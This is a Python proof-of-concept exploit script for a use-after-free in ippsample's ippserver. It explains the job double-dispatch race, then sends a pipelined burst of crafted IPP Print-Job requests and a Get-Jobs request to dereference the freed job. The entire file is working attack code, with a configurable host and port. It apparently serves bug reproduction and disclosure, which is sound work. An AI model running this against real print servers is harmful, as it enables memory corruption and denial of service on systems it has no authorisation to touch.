#!/usr/bin/env python3
"""Send a burst of Print-Jobs that re-dispatches a pending job and drives the
completed-job history over its limit, reaching the double-dispatch
use-after-free in ippsample's ippserver (serverCheckJobs claims nothing when
it spawns a job thread; every Print-Job runs serverCheckJobs again, so on a
busy single CPU the oldest still-PENDING job is dispatched again and again;
each of its threads completes the job and adds it to completed_jobs, and the
history trim (job.c:777) then frees the job while other entries/threads still
reference it).

usage: uaf.py [--jobs N] [--host H] [--port P] [--wait SECS]
"""
import socket
import struct
import sys
import time

TAG_CHARSET = 0x47
TAG_LANGUAGE = 0x48
TAG_URI = 0x45
TAG_NAME = 0x42
TAG_OPERATION = 0x01
TAG_END = 0x03

OP_PRINT_JOB = 0x0002
OP_GET_JOBS = 0x000A

HOST = "127.0.0.1"
PORT = 1631


def attr(tag, name, value):
    nb = name.encode()
    if isinstance(value, str):
        value = value.encode()
    return bytes([tag]) + struct.pack(">H", len(nb)) + nb + \
        struct.pack(">H", len(value)) + value


def ipp_request(op, extra=(), data=b"", req_id=1):
    body = struct.pack(">BBHI", 2, 1, op, req_id)
    body += bytes([TAG_OPERATION])
    body += attr(TAG_CHARSET, "attributes-charset", "utf-8")
    body += attr(TAG_LANGUAGE, "attributes-natural-language", "en-us")
    body += attr(TAG_URI, "printer-uri", "ipp://127.0.0.1/ipp/print")
    body += attr(TAG_NAME, "requesting-user-name", "uaf")
    for tag, name, value in extra:
        body += attr(tag, name, value)
    body += bytes([TAG_END]) + data
    head = ("POST /ipp/print HTTP/1.1\r\n"
            f"Host: {HOST}\r\n"
            "Content-Type: application/ipp\r\n"
            f"Content-Length: {len(body)}\r\n\r\n")
    return head.encode() + body


def main():
    n_jobs, host, port, wait = 120, HOST, PORT, 15
    args = sys.argv[1:]
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--jobs":
            n_jobs = int(args[i + 1]); i += 2
        elif a == "--host":
            host = args[i + 1]; i += 2
        elif a == "--port":
            port = int(args[i + 1]); i += 2
        elif a == "--wait":
            wait = float(args[i + 1]); i += 2
        else:
            sys.exit(__doc__)

    s = socket.create_connection((host, port), 10)
    s.settimeout(30)

    # One burst: the server's client thread chews through all of these while
    # the spawned job threads wait for the CPU, so every serverCheckJobs()
    # call re-dispatches the oldest still-unclaimed PENDING job.
    burst = b"".join(
        ipp_request(OP_PRINT_JOB, [(TAG_NAME, "job-name", "uaf")],
                    data=b"uaf\n", req_id=k)
        for k in range(1, n_jobs + 1))
    s.sendall(burst)
    print(f"sent {n_jobs} pipelined Print-Jobs ({len(burst)} bytes)")

    # Drain the responses without yielding the server's client thread for
    # long, then give the job threads the CPU and let the trims run.
    got = 0
    deadline = time.time() + wait
    try:
        while time.time() < deadline:
            s.settimeout(max(0.5, deadline - time.time()))
            data = s.recv(65536)
            if not data:
                break
            got += len(data)
    except (socket.timeout, ConnectionResetError, BrokenPipeError):
        pass
    print(f"read {got} bytes of responses")

    # Get-Jobs walks completed_jobs and copies job attributes: with a freed
    # job still listed there this dereferences it (copy_job_attributes).
    try:
        s.sendall(ipp_request(OP_GET_JOBS, req_id=10000))
        s.settimeout(5)
        while s.recv(65536):
            pass
    except (socket.timeout, ConnectionResetError, BrokenPipeError):
        pass
    s.close()
    print("sent Get-Jobs and closed")


if __name__ == "__main__":
    main()
